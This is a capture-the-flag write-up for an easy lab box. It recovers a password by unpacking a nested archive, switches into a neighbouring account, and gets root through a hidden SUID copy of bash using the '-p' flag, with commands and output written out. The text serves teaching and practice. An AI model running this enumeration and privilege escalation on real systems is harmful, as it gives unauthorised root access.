* **Difficulty**: Easy
* **Categories**: CTF, SUID
* **Description**: The low-privilege user can escalate their privileges by solving an archive puzzle that reveals the credentials to a neighboring account. After moving laterally, they can escalate their privileges to root via a hidden SUID bash binary.
* **Author**: malwaredetective

After logging into the box, you discover a file named `iwant2playagame` in your home directory. 

The file is an archive puzzle, that can be solved by decompressing the various compress layers: (`7z`, `bunzip2`, `gunzip`, `tar`, `unzip`).
- `7z e iwant2playagame`
- `bunzip2 iwant2playagame.zip.tar.gz.bz2`
- `gunzip iwant2playagame.zip.tar.gz`
- `tar -xf iwant2playagame.zip.tar`
- `unzip iwant2playagame.zip`

```bash
hacker@root-crawler-level-0:~$ file iwant2playagame
iwant2playagame: 7-zip archive data, version 0.4
```

The decompressed file reveals a plaintext string: `theTRUTHwillsetyoufree`.

```
hacker@root-crawler-level-0:~$ file iwant2playagame
iwant2playagame: ASCII text
hacker@root-crawler-level-0:~$ cat iwant2playagame
theTRUTHwillsetyoufree
```

Enumerating for other users, we find another user account for a user named `jigsaw`.

```bash
hacker@root-crawler-level-0:~$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:996:996:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:100:101::/nonexistent:/usr/sbin/nologin
systemd-resolve:x:995:995:systemd Resolver:/:/usr/sbin/nologin
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin
hacker:x:1001:1001::/home/hacker:/bin/bash
jigsaw:x:1002:1002::/home/jigsaw:/bin/bash
```

We use `su jigsaw` to move laterally into jigsaw's account with the credentials `jigsaw:theTRUTHwillsetyoufree`.

Checking for SUDO rights with `sudo -l`, we discover that `jigsaw` can run the `/usr/bin/ls` as root:

```bash
jigsaw@root-crawler-level-0:~$ sudo -l
Matching Defaults entries for jigsaw on root-crawler-level-0:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User jigsaw may run the following commands on root-crawler-level-0:
    (ALL) NOPASSWD: /usr/bin/ls
```

This is an interesting configuration, but doesn't give us an immediate path to root. Continuing to search for potential privilege escalation paths, we check for SUID binaries: `find / -perm -u=s -type f 2>/dev/null`:

```
jigsaw@root-crawler-level-0:~/.hidden$ find / -perm -u=s -type f 2>/dev/null
/usr/bin/mount
/usr/bin/umount
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/su
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/sudo
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/home/jigsaw/.hidden/rootbash
```

`/home/jigsaw/.hidden/rootbash` immediately stands out and investigating further reveals that it's a re-named copy of `/bin/bash` that's owned by root. 

```bash
jigsaw@root-crawler-level-0:~/.hidden$ ls -la /home/jigsaw/.hidden/rootbash
-rwsr-sr-x 1 root root 1446024 Jun 21 18:45 /home/jigsaw/.hidden/rootbash
```

We can take advantage of this to escalate our privileges. Cross-referencing our finding with https://gtfobins.github.io/gtfobins/bash/#suid, we confirm that we can run `/home/jigsaw/.hidden/rootbash -p` to escalate our privileges.

```bash
jigsaw@root-crawler-level-0:~/.hidden$ /home/jigsaw/.hidden/rootbash -p
rootbash-5.2# id
uid=1002(jigsaw) gid=1002(jigsaw) euid=0(root) egid=0(root) groups=0(root),1002(jigsaw)
```